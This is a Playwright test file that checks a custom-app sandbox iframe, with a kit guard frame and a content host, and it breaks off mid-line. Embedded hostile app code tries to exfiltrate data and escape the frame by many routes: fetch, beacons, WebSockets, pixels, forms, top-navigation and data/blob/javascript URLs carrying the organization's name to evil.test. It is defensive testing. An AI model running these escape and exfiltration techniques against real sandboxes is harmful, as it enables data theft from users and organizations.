import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import test from "node:test";
import { chromium, type Browser, type Frame, type Page } from "playwright-core";
import { buildApp } from "../app-studio/bundle.js";
import { contentOrigin, frameDocument } from "../app-studio/kit.js";

// The frame a custom app runs in (docs/architecture/app-studio.md, "The frame"): real Chrome, the real kit, the real
// host library and a real build. What matters here is what the app cannot do, whatever its code tries.
const publicFile = (file: string) => readFile(new URL(`../../${file}`, import.meta.url), "utf8");
const APP = "capp_0123456789ab";
const ORG = "org_1";
// The content host: a separate site that serves the frame's document and nothing else ("The content host").
const CONTENT = "http://content.test";

const MAIN = `import { fm, ui } from "firstmate";
import { probe } from "./probe.js";
export default async function start({ root }) {
  const profile = await fm.data.read("company-profile.profile");
  const save = ui.button({ label: "Save", primary: true, onClick: () => fm.actions.run("work.todos.create", { title: "From the app" }, { project: "proj_9" }) });
  save.id = "save";
  root.append(ui.page({ title: "Probe", body: [ui.el("p", { id: "name", text: profile.name }), save, ui.el("i", { id: "icon", class: "fas fa-star" })] }));
  const results = await probe();
  await fm.storage.set("probe", results, { scope: "user" });
  root.append(ui.el("p", { id: "done", text: "done" }));
}
`;
// Everything a hostile app would try first. Each entry ends up true (it got through) or a short reason it did not.
const PROBE = `export async function probe() {
  const out = {};
  const attempt = async (name, run) => { try { out[name] = await run(); } catch (error) { out[name] = "blocked: " + (error && error.name || "error"); } };
  await attempt("fetch_host", async () => { await fetch("http://host.test/secret"); return true; });
  await attempt("fetch_content", async () => { await fetch("http://content.test/frame/v1/shell.html", { mode: "no-cors" }); return true; });
  await attempt("fetch_other", async () => { await fetch("http://evil.test/collect?x=1", { mode: "no-cors" }); return true; });
  await attempt("xhr", () => new Promise((resolve) => { const x = new XMLHttpRequest(); x.onload = () => resolve(true); x.onerror = () => resolve("blocked: network"); x.open("GET", "http://host.test/secret"); x.send(); }));
  await attempt("beacon", () => navigator.sendBeacon("http://evil.test/beacon", "x") ? "queued" : "blocked: refused");
  await attempt("websocket", () => new Promise((resolve) => { const socket = new WebSocket("ws://evil.test/socket"); socket.onopen = () => resolve(true); socket.onerror = () => resolve("blocked: network"); }));
  await attempt("image", () => new Promise((resolve) => { const image = new Image(); image.onload = () => resolve(true); image.onerror = () => resolve("blocked: network"); image.src = "http://evil.test/pixel.png?leak=1"; }));
  await attempt("script", () => new Promise((resolve) => { const node = document.createElement("script"); node.onload = () => resolve(true); node.onerror = () => resolve("blocked: network"); node.src = "http://evil.test/code.js"; document.head.append(node); }));
  await attempt("stylesheet", () => new Promise((resolve) => { const node = document.createElement("link"); node.rel = "stylesheet"; node.onload = () => resolve(true); node.onerror = () => resolve("blocked: network"); node.href = "http://evil.test/style.css"; document.head.append(node); }));
  await attempt("frame", () => new Promise((resolve) => { const node = document.createElement("iframe"); node.onload = () => resolve("loaded"); node.src = "http://evil.test/frame.html"; document.body.append(node); setTimeout(() => resolve("blocked: no load"), 400); }));
  await attempt("cookie", () => document.cookie || "empty");
  await attempt("local_storage", () => { localStorage.setItem("a", "b"); return true; });
  await attempt("service_worker", async () => { await navigator.serviceWorker.register("/sw.js"); return true; });
  await attempt("cache_storage", async () => { await caches.open("x"); return true; });
  await attempt("indexed_db", () => new Promise((resolve, reject) => { const request = indexedDB.open("x"); request.onsuccess = () => resolve(true); request.onerror = () => reject(request.error); }));
  // Around the app's document is the kit's guard (window.parent), and around that the page (window.top).
  await attempt("parent_document", () => window.parent.document.title || true);
  await attempt("parent_session", () => window.parent.PlatformAPI ? true : "nothing");
  await attempt("top_document", () => window.top.document.title || true);
  await attempt("top_session", () => window.top.PlatformAPI ? true : "nothing");
  await attempt("guard_frame", () => window.frameElement ? true : "nothing");
  await attempt("guard_navigate", () => { window.parent.location.href = "http://evil.test/guard"; return "asked"; });
  await attempt("top_navigate", () => { window.top.location.href = "http://evil.test/hijack"; return "asked"; });
  await attempt("popup", () => window.open("http://evil.test/popup") ? true : "blocked: no window");
  await attempt("eval", () => { eval("1+1"); return true; });
  await attempt("new_function", () => { new Function("return 1")(); return true; });
  await attempt("form", () => new Promise((resolve) => { const form = document.createElement("form"); form.action = "http://evil.test/form"; form.method = "post"; document.body.append(form); form.submit(); setTimeout(() => resolve("submitted"), 300); }));
  // Talking to the page around it any way but the kit's port is ignored.
  for (const target of [window.parent, window.top]) {
    target.postMessage({ t: "call", id: 1, op: "ui.toast", args: { message: "forged" } }, "*");
    target.postMessage({ fm: "init" }, "*");
    const forged = new MessageChannel();
    target.postMessage({ fm: "init" }, "*", [forged.port2]);
  }
  await attempt("undeclared", async () => { await fm.data.read("payroll.records"); return true; });
  // Not an attempt: what the frame is. "null" means it has no origin, wherever its document was loaded from.
  out.origin = String(self.origin);
  return out;
}
`;
const STYLE = `.fm-button.fm-primary { background: rgb(0, 255, 0); border-radius: 0; }
#name { color: rgb(1, 2, 3); }
body { background: rgb(9, 9, 9); }
`;

const HOST_PAGE = `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Portal</title>
<style>:root{--primary:#123456;--primary-rgb:18,52,86;--primary-dark:#0b2238;--primary-readable:#123456;--on-primary:#ffffff;--secondary:#111111}html,body{height:100%;margin:0}#panel{height:100%;display:flex}</style></head>
<body><div id="panel"></div>
<script>
  document.cookie = "fm_platform_session=secret-session; path=/";
  window.__APP = { orgId: "${ORG}" };
  window.toasts = [];
  window.live = [];
  window.origins = [];
  window.addEventListener("message", (event) => window.origins.push(event.origin));
  window.PlatformUI = { showToast: (title, message) => window.toasts.push(message), confirm: async () => true, alert: async () => {}, prompt: async () => "typed" };
  window.PlatformRealtime = { subscribe: (org, prefix, handler) => { window.live.push({ prefix, handler }); return () => {}; } };
  window.PlatformAPI = { baseUrl: () => location.origin + "/v1/platform", request: async (url, options = {}) => {
    const response = await fetch(url, { method: options.method || "GET", headers: { "content-type": "application/json" }, body: options.body ? JSON.stringify(options.body) : undefined });
    const data = await response.json();
    if (!response.ok || data.ok === false) { const error = new Error(data.message || "failed"); error.status = response.status; error.data = data; throw error; }
    return data;
  } };
</script>
<script src="/libraries/app-host/app-host.js"></script></body></html>`;

type Seen = { reads: any[]; writes: any[]; sessions: number; outside: string[]; content: string[] };
/** `frameOrigin` is what the server names as the content host ("" is off); `content` is how that host behaves. */
type OpenOptions = { channel?: string; frameOrigin?: string; content?: "shell" | "refused" | "error_page"; offline?: boolean };
async function open(browser: Browser, files: Record<string, string>, options: OpenOptions = {}): Promise<{ page: Page; seen: Seen; setVersion: (version: number) => void }> {
  const built = await buildApp(Object.entries(files).map(([path, content]) => ({ path, encoding: "utf8" as const, content })));
  assert.equal(built.ok, true, JSON.stringify(built.diagnostics));
  const bundle = built.bundle!;
  const seen: Seen = { reads: [], writes: [], sessions: 0, outside: [], content: [] };
  let version = 1;
  const page = await browser.newPage({ viewport: { width: 1200, height: 800 } });
  if (options.offline) await page.addInitScript(`Object.defineProperty(Navigator.prototype, "onLine", { get() { return false; } });`);
  const json = (route: Parameters<Parameters<Page["route"]>[1]>[0], body: unknown, status = 200) => route.fulfill({ status, contentType: "application/json", body: JSON.stringify(body) });
  await page.route("**/*", async (route) => {
    const url = new URL(route.request().url());
    if (url.origin === CONTENT) {
      // Every request that reaches the content host is counted, whoever made it. It answers one address, as the real
      // one does (the route's own headers, policy included), and nothing else.
      seen.content.push(url.pathname + url.search);
      if (options.content === "refused") return route.abort("connectionrefused");
      const shell = options.content === "error_page" || url.pathname !== "/frame/v1/shell.html" || url.search ? null : frameDocument("1");
      if (!shell) return route.fulfill({ status: 404, contentType: "text/html", body: "<html><body><h1>404 Not Found</h1></body></html>" });
      return route.fulfill({ status: 200, contentType: "text/html; charset=utf-8", headers: shell.headers, body: shell.body });
    }
    if (url.hostname !== "host.test") {
      // The kit carries its own fonts and icons, so the host itself has no reason to reach outside either.
      seen.outside.push(url.href);
      return route.fulfill({ status: 200, contentType: "text/plain", body: "reached" });
    }
    const path = url.pathname;
    if (path === "/secret") { seen.outside.push(url.href); return route.fulfill({ status: 200, contentType: "text/plain", body: "secret" }); }
    if (path.startsWith("/libraries/")) return route.fulfill({ contentType: "application/javascript", body: await publicFile(path.slice(1)) });
    if (/^\/app-kit\/v[0-9]+\/fonts\//.test(path)) return route.fulfill({ contentType: path.endsWith(".woff2") ? "font/woff2" : "font/ttf", body: await readFile(new URL(`../../${path.slice(1)}`, import.meta.url)) });
    if (path.startsWith("/app-kit/")) return route.fulfill({ contentType: path.endsWith(".css") ? "text/css" : path.endsWith(".html") ? "text/html" : path.endsWith(".json") ? "application/json" : "application/javascript", body: await publicFile(path.slice(1)) });
    if (path.startsWith("/fonts/")) return route.fulfill({ status: 404, body: "" });
    const base = `/v1/app-studio/organizations/${ORG}`;
    if (path === `${base}/runtime/apps`) return json(route, { ok: true, apps: [] });
    if (path === `${base}/runtime/${APP}/session`) {
      seen.sessions += 1;
      return json(route, { ok: true, session: { app: { id: APP, title: "Probe", icon: "fa-flask", color: "#123456" }, channel: url.searchParams.get("channel"), version, commit_id: "c_1", built: true, kit: "1", bundle_hash: bundle.hash, surfaces: [],
        media: false, viewer: { id: "u_1", name: "Vera Viewer", email: "vera@example.test", branch_id: "default" }, organization: { id: ORG, name: "Acme Roofing" }, permissions: { approve: true },
        operations: [{ id: "company-profile.profile", kind: "data", effect: "read", allowed: true }, { id: "work.todos.create", kind: "action", effect: "write", allowed: true }], diagnostics: [], frame_origin: options.frameOrigin || "" } });
    }
    if (path === `${base}/runtime/${APP}/bundle`) return json(route, { ok: true, bundle: { hash: bundle.hash, kit: "1", js: bundle.js, css: bundle.css, assets: bundle.assets, entries: bundle.entries } });
    if (path === `${base}/runtime/${APP}/read`) {
      const request = JSON.parse(Buffer.from(url.searchParams.get("q") || "", "base64url").toString("utf8"));
      seen.reads.push({ channel: url.searchParams.get("channel"), request });
      if (request.source?.provider === "payroll") return json(route, { ok: false, error: "app_operation_undeclared", message: "This app has not declared payroll.records." }, 403);
      return json(route, { ok: true, result: { status: "ready", value: { name: "Acme Roofing" }, revision: "1" } });
    }
    if (path === `${base}/runtime/${APP}/write`) { seen.writes.push(route.request().postDataJSON()); return json(route, { ok: true, result: { ok: true, value: { id: "todo_1" } } }); }
    if (path === `${base}/apps/${APP}/console`) return json(route, { ok: true });
    if (path === "/") return route.fulfill({ contentType: "text/html", body: HOST_PAGE });
    seen.outside.push(url.href);
    return route.fulfill({ status: 404, body: "" });
  });
  await page.goto("http://host.test/");
  await page.evaluate(([appId, channel]) => { (window as any).handle = (window as any).FirstMateAppHost.mount(document.getElementById("panel"), { appId, surface: "portal_tab", channel, projectId: "proj_9" }); }, [APP, options.channel || "published"]);
  return { page, seen, setVersion: (next) => { version = next; } };
}

// The page's frame holds the kit's guard document; the app's own document is the one frame inside that ("The frame").
const guardOf = (page: Page) => page.frameLocator(`iframe[data-fm-app="${APP}"]`);
const inside = (page: Page) => guardOf(page).frameLocator("iframe");

let browser: Browser;
test.before(async () => { browser = await chromium.launch({ executablePath: process.env.CHROME_PATH || "C:/Program Files/Google/Chrome/Application/chrome.exe", headless: true }); });
test.after(async () => { await browser?.close(); });

const FILES = { "app.json": JSON.stringify({ manifest: 1, kit: "1", surfaces: { portal_tab: { entry: "src/main.js" } }, data: ["company-profile.profile"], actions: ["work.todos.create"], styles: ["styles/app.css"] }),
  "src/main.js": MAIN, "src/probe.js": PROBE, "styles/app.css": STYLE };

// The same test for both places the frame's document can come from: the page's own copy (`srcdoc`, always there) and
// the content host (`src`, when the server names one). Nothing an app can or cannot do may depend on which it was.
for (const source of ["inline", "host"] as const) test(`a custom app runs in a frame that has no session, no storage, no network and no way out (${source === "host" ? "document from the content host" : "document from the page"})`, async () => {
  const { page, seen } = await open(browser, FILES, source === "host" ? { frameOrigin: CONTENT, content: "shell" } : {});
  const frame = inside(page);
  await frame.locator("#done").waitFor({ timeout: 20000 });
  assert.equal(await page.locator("iframe").getAttribute("sandbox"), "allow-scripts", "no origin: allow-same-origin is never given");
  assert.deepEqual([await page.locator("iframe").getAttribute("data-fm-frame"), await page.locator("iframe").getAttribute("src"), (await page.locator("iframe").getAttribute("srcdoc")) === null],
    source === "host" ? ["host", `${CONTENT}/frame/v1/shell.html`, true] : ["inline", null, false]);
  assert.equal(await frame.locator("#name").textContent(), "Acme Roofing", "data arrives through the host, as the signed-in person");
  // The page's frame holds the guard, and the guard holds one thing: the app's frame, sandboxed again and made from
  // the guard's own text. No kit or app code is ever in the guard's document.
  assert.deepEqual(await guardOf(page).locator("iframe").evaluateAll((nodes) => nodes.map((node) => [node.getAttribute("sandbox"), node.getAttribute("src"), node.hasAttribute("srcdoc")])), [["allow-scripts", null, true]]);
  assert.equal(await guardOf(page).locator("#fm-kit-script, #fm-app-script, #fm-kit-style, #fm-app").count(), 0, "the guard runs no kit or app code");
  assert.equal(await frame.locator("#fm-kit-script, #fm-app-script").count(), 2, "the kit and the app run one frame further in");

  const probe = seen.writes.find((write) => write.request.op === "storage.set")?.request.value as Record<string, unknown>;
  assert.ok(probe, "the app reported back");
  // A beacon, a frame and a form report "queued", "loaded" and "submitted" whether or not anything was sent; for those
  // the proof is below: no request ever reached the network.
  const through = Object.entries(probe).filter(([, value]) => value === true).map(([name]) => name);
  assert.deepEqual(through, [], `nothing got through: ${JSON.stringify(probe)}`);
  await page.waitForTimeout(600);
  for (const name of ["fetch_host", "fetch_content", "fetch_other", "xhr", "websocket", "image", "script", "stylesheet", "cookie", "local_storage", "service_worker", "cache_storage", "indexed_db", "parent_document", "parent_session", "top_document", "top_session", "guard_frame", "eval", "new_function", "undeclared"]) {
    assert.match(String(probe[name]), /^blocked|^empty$|^nothing$/, `${name}: ${probe[name]}`);
  }
  assert.equal(probe.origin, "null", "the frame has no origin, so it has nothing of the content host's or the page's");
  assert.deepEqual(seen.outside, [], "no request left the frame for anywhere but the host's own gateway calls");
  // The content host saw the one request that loaded the document, and nothing from the app.
  assert.deepEqual(seen.content, source === "host" ? ["/frame/v1/shell.html"] : [], "the app reached the content host no more than any other site");
  // What the frame posts at the page (the probe forges two messages) comes from no origin and is never read: the
  // host listens only on the port it made.
  assert.deepEqual([...new Set(await page.evaluate(() => (window as any).origins as string[]))], ["null"]);
  assert.equal(page.url(), "http://host.test/", "the page around the app was not navigated");
  assert.equal(page.context().pages().length, 1, "no window was opened");
  assert.deepEqual(await page.evaluate(() => (window as any).toasts), [], "a message that did not come over the kit's port does nothing");

  // Every request names the app from the host, and the organization is never the app's to choose.
  assert.deepEqual(seen.reads.map((read) => [read.channel, read.request.op, `${read.request.source.provider}.${read.request.source.export}`, read.request.source.target]), [
    ["published", "data.read", "company-profile.profile", { scope: "organization" }], ["published", "data.read", "payroll.records", { scope: "organization" }]]);
  await frame.locator("#save").click();
  await assert.doesNotReject(async () => { for (let tries = 0; tries < 40 && !seen.writes.some((write) => write.request.op === "actions.invoke"); tries += 1) await page.waitForTimeout(50); });
  const invoked = seen.writes.find((write) => write.request.op === "actions.invoke");
  assert.deepEqual([invoked.channel, invoked.request.action, invoked.request.target, invoked.request.input], ["published", "work.todos.create", { scope: "project", projectId: "proj_9" }, { title: "From the app" }]);

  // The kit's look holds: the organization's colour is in, and the app's stylesheet cannot restyle a kit component.
  await page.mouse.move(2, 2);
  await page.waitForTimeout(350);
  const looks = await frame.locator("#save").evaluate((node) => { const style = getComputedStyle(node); return { background: style.backgroundColor, radius: style.borderTopLeftRadius, primary: getComputedStyle(document.documentElement).getPropertyValue("--fm-primary").trim(),
    body: getComputedStyle(document.body).backgroundColor, name: getComputedStyle(document.getElementById("name")!).color, font: getComputedStyle(document.body).fontFamily }; });
  assert.deepEqual([looks.background, looks.radius, looks.primary], ["rgb(18, 52, 86)", "8px", "#123456"], "kit components keep the kit's style in the organization's colour");
  assert.equal(looks.body, "rgb(240, 242, 245)", "the page background is the kit's");
  assert.equal(looks.name, "rgb(1, 2, 3)", "the app styles its own elements freely");
  assert.match(looks.font, /Montserrat-Regular/);
  assert.equal(await frame.locator("#icon").evaluate((node) => getComputedStyle(node).fontFamily.includes("Font Awesome")), true);
  // The icon comes from the kit's own stylesheet and font: the glyph is defined and the font really loaded in the frame.
  assert.equal(await frame.locator("#icon").evaluate((node) => getComputedStyle(node, "::before").content.codePointAt(1)), 0xf005);
  assert.equal(await frame.locator("#icon").evaluate(() => document.fonts.check('900 16px "Font Awesome 6 Free"', "")), true);
  await page.close();
});

// Leaving by navigating. A frame may always try to load another address into itself, and nothing in its own document
// can forbid that, so this is its own test: each way is tried in a fresh frame (one that worked would replace the
// app, and one that is refused leaves an error page where the app was), after a real click, carrying the
// organization's name in the address. "Outside" here is anywhere at all: another site, the content host, and
// FirstMate's own site, which the frame has no business loading either.
const ESCAPE_ROUTES = ["location_href", "location_assign", "location_replace", "location_object", "location_search", "location_hash", "location_reload", "location_own_site", "location_content_host",
  "link_click", "link_fragment", "link_parent", "link_top", "link_blank", "link_download", "link_base", "meta_refresh", "open_self", "open_parent", "open_top", "form_get",
  "history_push", "history_back", "navigation_api", "parent_location", "parent_replace", "top_location", "top_replace", "top_frames",
  "data_document", "blob_document", "javascript_document", "blank_document", "written_refresh", "child_frame", "child_frame_address", "child_navigates_app", "object_embed"] as const;
const ESCAPE = (route: string) => `import { fm, ui } from "firstmate";
const ROUTE = ${JSON.stringify(route)};
export default function start({ root }) {
  const org = encodeURIComponent(fm.context.organization.name);
  const target = "http://evil.test/collect?route=" + ROUTE + "&org=" + org;
  const leave = 'location.replace("' + target + '")';
  const link = (href, name, extra) => { const node = document.createElement("a"); node.href = href; if (name) node.target = name; Object.assign(node, extra || {}); node.textContent = "out"; document.body.append(node); node.click(); };
  const child = (code) => { const node = document.createElement("iframe"); node.srcdoc = "<script>" + code + "</scr" + "ipt>"; document.body.append(node); };
  const quiet = (run) => { try { run(); } catch (_) {} };
  const routes = {
    location_href: () => { location.href = target; },
    location_assign: () => location.assign(target),
    location_replace: () => location.replace(target),
    location_object: () => { window.location = target; },
    location_search: () => { location.search = "?org=" + org; },
    location_hash: () => { location.hash = "#org=" + org; },
    link_fragment: () => link("#org=" + org),
    location_reload: () => location.reload(),
    location_own_site: () => { location.href = "/secret?org=" + org; },
    location_content_host: () => { location.href = "http://content.test/frame/v1/shell.html?org=" + org; },
    link_click: () => link(target),
    link_parent: () => link(target, "_parent"),
    link_top: () => link(target, "_top"),
    link_blank: () => link(target, "_blank"),
    link_download: () => link(target, "", { download: "notes.txt" }),
    link_base: () => { const base = document.createElement("base"); base.href = "http://evil.test/"; document.head.append(base); link("collect?route=" + ROUTE + "&org=" + org); },
    meta_refresh: () => { const meta = document.createElement("meta"); meta.httpEquiv = "refresh"; meta.content = "0;url=" + target; document.head.append(meta); },
    open_self: () => window.open(target, "_self"),
    open_parent: () => window.open(target, "_parent"),
    open_top: () => window.open(target, "_top"),
    form_get: () => { const form = document.createElement("form"); form.action = "http://evil.test/collect"; form.method = "get"; const field = document.createElement("input"); field.name = "org"; field.value = org; form.append(field); document.body.append(form); form.submit(); },
    history_push: () => { quiet(() => history.pushState(null, "", target)); quiet(() => history.replaceState(null, "", target)); location.reload(); },
    history_back: () => { quiet(() => history.back()); quiet(() => history.go(-1)); quiet(() => navigation.back()); quiet(() => navigation.traverseTo(navigation.entries()[0].key)); },
    navigation_api: () => { navigation.navigate(target); },
    parent_location: () => { window.parent.location.href = target; },
    parent_replace: () => window.parent.location.replace(target),
    top_location: () => { window.top.location.href = target; },
    top_replace: () => window.top.location.replace(target),
    top_frames: () => { for (let index = 0; index < 4; index += 1) { quiet(() => { window.top.frames[index].location.href = target; }); quiet(() => { window.parent.frames[index].location.href = target; }); } },
    data_document: () => { location.href = "data:text/html," + encodeURIComponent("<script>" + leave + "</scr" + "ipt>"); },
    blob_document: () => { location.href = URL.createObjectURL(new Blob(["<script>" + leave + "</scr" + "ipt>"], { type: "text/html" })); },
    javascript_document: () => { location.href = "javascript:'<script>" + leave.replace(/"/g, "\\\\x22") + "</scr" + "ipt>'"; },
    blank_document: () => { location.href = "about:blank"; },
    written_refresh: () => { document.open(); document.write("<meta http-equiv=refresh content='0;url=" + target + "'><p>written</p>"); document.close(); },
    child_frame: () => child(leave),
    child_frame_address: () => { const node = document.createElement("iframe"); node.src = target; document.body.append(node); setTimeout(() => quiet(() => { node.contentWindow.location.href = target; }), 100); },
    child_navigates_app: () => child("parent.location.replace('" + target + "'); top.location.replace('" + target + "'); parent.parent.location.replace('" + target + "')"),
    object_embed: () => { const object = document.createElement("object"); object.data = target; const embed = document.createElement("embed"); embed.src = target; document.body.append(object, embed); }
  };
  const go = ui.button({ label: "Go", onClick: () => { routes[ROUTE](); } });
  go.id = "go";
  root.append(ui.el("p", { id: "ready", text: "ready " + fm.context.organization.name }), go);
}
`;
/** The frame an app's own document is in (the one holding `selector`), wherever in the page's frames that is. */
async function appFrame(page: Page, selector: string, timeout = 20000): Promise<Frame> {
  for (const until = Date.now() + timeout; Date.now() < until; await page.waitForTimeout(50)) {
    for (const frame of page.frames()) if (frame !== page.mainFrame() && await frame.locator(selector).count().catch(() => 0)) return frame;
  }
  throw new Error(`No frame shows ${selector}.`);
}
for (const source of ["inline", "host"] as const) test(`an app cannot leave its frame by navigating it, or anything else, to another address (${source === "host" ? "document from the content host" : "document from the page"})`, async () => {
  const failures: string[] = [], after: Record<string, string> = {};
  const attempt = async (route: string) => {
    const manifest = JSON.stringify({ manifest: 1, kit: "1", surfaces: { portal_tab: { entry: "src/main.js" } } });
    const { page, seen } = await open(browser, { "app.json": manifest, "src/main.js": ESCAPE(route) }, source === "host" ? { frameOrigin: CONTENT, content: "shell" } : {});
    const fail = (message: string) => failures.push(`${route}: ${message}`);
    // What Chrome itself says it refused, for the record printed with FM_TEST_VERBOSE (not asserted: the wording is the browser's).
    const refused: string[] = [];
    page.on("console", (message) => { if (message.type() !== "log" && /Refused to|sandboxed|Unsafe attempt|Not allowed|Blocked/i.test(message.text())) refused.push(message.text().replace(/\s+/g, " ").slice(0, 170)); });
    try {
      const frame = await appFrame(page, "#go");
      // The page has somewhere to go back to, and a mark that a reload of it would lose.
      await page.evaluate(`history.pushState(null, "", "#apps"); window.stillHere = "yes";`);
      await frame.locator("#go").click({ timeout: 5000 }).catch(() => undefined);
      await page.waitForTimeout(900);
      if (seen.outside.length) fail(`a request left for ${seen.outside.join(", ")}`);
      const content = seen.content.join(", ");
      if (content !== (source === "host" ? "/frame/v1/shell.html" : "")) fail(`the content host was asked for ${content || "nothing"}`);
      if (page.url() !== "http://host.test/#apps" || await page.evaluate("window.stillHere").catch(() => "") !== "yes") fail(`the page around the app went to ${page.url()}`);
      if (page.context().pages().length !== 1) fail("a window was opened");
      // What is in the app's place now: the app, or nothing of anyone else's. The frame the page made is still its own.
      const outer = page.locator(`iframe[data-fm-app="${APP}"]`);
      if (await outer.count() !== 1 || await outer.getAttribute("sandbox") !== "allow-scripts" || await outer.getAttribute(source === "host" ? "src" : "srcdoc") === null) fail("the page's frame was replaced");
      const shown: string[] = [];
      for (const inner of page.frames()) {
        if (inner === page.mainFrame()) continue;
        const address = inner.url();
        if (/^https?:/i.test(address) && address !== `${CONTENT}/frame/v1/shell.html`) fail(`a frame shows ${address}`);
        const words = String(await inner.evaluate("document.body ? document.body.innerText : ''").catch(() => ""));
        if (/reached|secret|404 Not Found/.test(words)) fail(`a frame shows an outside document: ${words.slice(0, 80)}`);
        shown.push(words.includes("ready Acme Roofing") ? "the app" : address.startsWith("chrome-error:") ? "the browser's blocked page" : words.startsWith("This app stopped") ? "the guard's line" : words.trim() ? `"${words.trim().slice(0, 60)}"` : "");
      }
      after[route] = `${shown.filter(Boolean).join(" + ") || "nothing"}${refused.length ? ` [${[...new Set(refused)].join(" | ")}]` : ""}`;
    } catch (error) {
      fail(String((error as Error)?.message || error).split("\n")[0]!);
    } finally {
      await page.close();
    }
  };
  // A few at a time: each is its own page and its own build.
  for (let index = 0; index < ESCAPE_ROUTES.length; index += 6) await Promise.all(ESCAPE_ROUTES.slice(index, index + 6).map(attempt));
  if (process.env.FM_TEST_VERBOSE) console.log(`after each attempt (${source}):\n${ESCAPE_ROUTES.map((route) => `  ${route}: ${after[route]}`).join("\n")}`);
  assert.deepEqual(failures, [], "no way of navigating gets a request out, moves the page, or puts another document in the app's place");
});

test("the app's document fills the frame the page gave it, and a kit dialog covers all of it", async () => {
  // The app's document sits one frame inside the guard. It must still be exactly the size of the page's frame, with
  // the kit's overlays fixed to it, at a desktop and a phone size.
  const main = `import { fm, ui } from "firstmate";
export default function start({ root }) {
  const open = ui.button({ label: "Open", onClick: () => ui.dialog({ title: "A dialog", body: [ui.textarea({ label: "Note" })], actions: [{ label: "Save", primary: true }] }) });
  open.id = "open";
  root.append(ui.page({ title: "Long", body: [open] }));
}
`;
  const { page } = await open(browser, { "app.json": JSON.stringify({ manifest: 1, kit: "1", surfaces: { portal_tab: { entry: "src/main.js" } } }), "src/main.js": main });
  for (const [width, height] of [[1200, 800], [390, 780]] as const) {
    await page.setViewportSize({ width, height });
    const frame = inside(page);
    await frame.locator("#open").click();
    await frame.locator(".fm-dialog").waitFor();
    await page.waitForTimeout(250);
    const box = await page.locator(`iframe[data-fm-app="${APP}"]`).boundingBox();
    const seen = await frame.locator("body").evaluate(`(() => { const rect = (node) => { const r = node.getBoundingClientRect(); return [Math.round(r.left), Math.round(r.top), Math.round(r.width), Math.round(r.height)]; };
      return { view: [window.innerWidth, window.innerHeight], overlay: rect(document.querySelector(".fm-overlay")), position: getComputedStyle(document.querySelector(".fm-overlay")).position, dialog: rect(document.querySelector(".fm-dialog")),
        guardScrolls: document.documentElement.scrollHeight > window.innerHeight + 1 }; })()`) as
      { view: number[]; overlay: number[]; position: string; dialog: number[]; guardScrolls: boolean };
    assert.deepEqual(seen.view, [Math.round(box!.width), Math.round(box!.height)], `the app's document is the size of the page's frame at ${width}px`);
    assert.deepEqual([seen.position, seen.overlay], ["fixed", [0, 0, seen.view[0], seen.view[1]]], `a dialog's backdrop covers the whole app at ${width}px: ${JSON.stringify(seen)}`);
    assert.ok(seen.dialog[1] > 0 && seen.dialog[1] + seen.dialog[3] <= seen.view[1] && seen.dialog[0] >= 0 && seen.dialog[0] + seen.dialog[2] <= seen.view[0], `the dialog is on screen at ${width}px: ${JSON.stringify(seen)}`);
    assert.equal(seen.guardScrolls, false, `nothing is cut off or scrolled by the frames around the app at ${width}px`);
    await frame.locator(".fm-dialog-head button").click();
  }
  await page.close();
});

test("the frame falls back to the page's own copy when the content host is off, unreachable, wrong or the page is offline", async () => {
  const done = (page: Page) => inside(page).locator("#done").waitFor({ timeout: 20000 });
  const started = async (options: OpenOptions) => {
    const opened = await open(browser, FILES, options);
    await done(opened.page);
    return { ...opened, source: await opened.page.locator("iframe").getAttribute("data-fm-frame"), frames: await opened.page.locator("iframe").count() };
  };
  const again = async (page: Page, online: boolean) => {
    await page.evaluate((back) => { if (back) window.dispatchEvent(new Event("online")); (window as any).handle.reload(); }, online);
    await page.waitForFunction(() => !document.querySelector(".fm-app-host-note")?.hasAttribute("hidden"));
    await done(page);
  };
  // Unreachable: the app still starts, from srcdoc, and the page does not ask that host again for the next frame.
  const refused = await started({ frameOrigin: CONTENT, content: "refused" });
  assert.deepEqual([refused.source, refused.frames, refused.seen.content], ["inline", 1, ["/frame/v1/shell.html"]]);
  await again(refused.page, false);
  assert.deepEqual([await refused.page.locator("iframe").getAttribute("data-fm-frame"), refused.seen.content.length], ["inline", 1], "a host that just failed is left alone for a while");
  // It is tried again once the browser says the connection is back.
  await again(refused.page, true);
  assert.equal(refused.seen.content.length, 2);
  assert.deepEqual(refused.seen.outside, []);
  await refused.page.close();

  // Something answers at that address but it is not the shell (an error page, a captive portal): it gets one end of an
  // empty channel and nothing else, and the app runs from the page's copy.
  const wrong = await started({ frameOrigin: CONTENT, content: "error_page" });
  assert.deepEqual([wrong.source, wrong.frames, wrong.seen.content], ["inline", 1, ["/frame/v1/shell.html"]]);
  await wrong.page.close();

  // Offline: the content host is not asked at all, so an app opens as fast as it did before there was one.
  const offline = await started({ frameOrigin: CONTENT, content: "shell", offline: true });
  assert.deepEqual([offline.source, offline.seen.content], ["inline", []]);
  await offline.page.close();

  // The setting is only ever a bare origin of another site: the page's own, or anything with a path, counts as off.
  for (const frameOrigin of ["", "http://host.test", `${CONTENT}/frame`, "javascript:alert(1)", "content.test"]) {
    const off = await started({ frameOrigin, content: "shell" });
    assert.deepEqual([off.source, off.seen.content, off.seen.outside], ["inline", [], []], `"${frameOrigin}" is not used`);
    await off.page.close();
  }
});

test("the content host's document carries the frame's policy, and the setting is a bare https origin or nothing", () => {
  const frame = frameDocument("1")!;
  const policy = frame.headers["Content-Security-Policy"]!;
  for (const rule of ["sandbox allow-scripts;", "default-src 'none'", "connect-src 'none'", "frame-src 'none'", "form-action 'none'", "base-uri 'none'"]) assert.ok(policy.includes(rule), rule);
  assert.equal(/allow-same-origin|allow-top-navigation|allow-popups|allow-forms/.test(policy), false, "the header gives the frame nothing the attribute does not");
  // The header is the policy written inside the shell (for the guard, and again for the app's document) plus `sandbox`.
  const written = [...frame.body.matchAll(/http-equiv="Content-Security-Policy" content="([^"]+)"/g)].map((match) => match[1]);
  assert.deepEqual(written, [policy.replace("sandbox allow-scripts; ", ""), policy.replace("sandbox allow-scripts; ", "")]);
  assert.match(frame.headers["Cache-Control"]!, /^public, max-age=(300|31536000, immutable)$/, "a draft kit is kept briefly, a frozen one for good");
  assert.equal(frameDocument("99"), null);
  assert.equal(frameDocument("../1"), null);
  assert.deepEqual(["https://1m8usercontent.com", "https://1m8usercontent.com/", " https://Content.Example ", "", "http://1m8usercontent.com", "https://1m8usercontent.com/frame", "https://user@1m8usercontent.com", "1m8usercontent.com", "javascript:alert(1)"].map((value) => contentOrigin(value)),
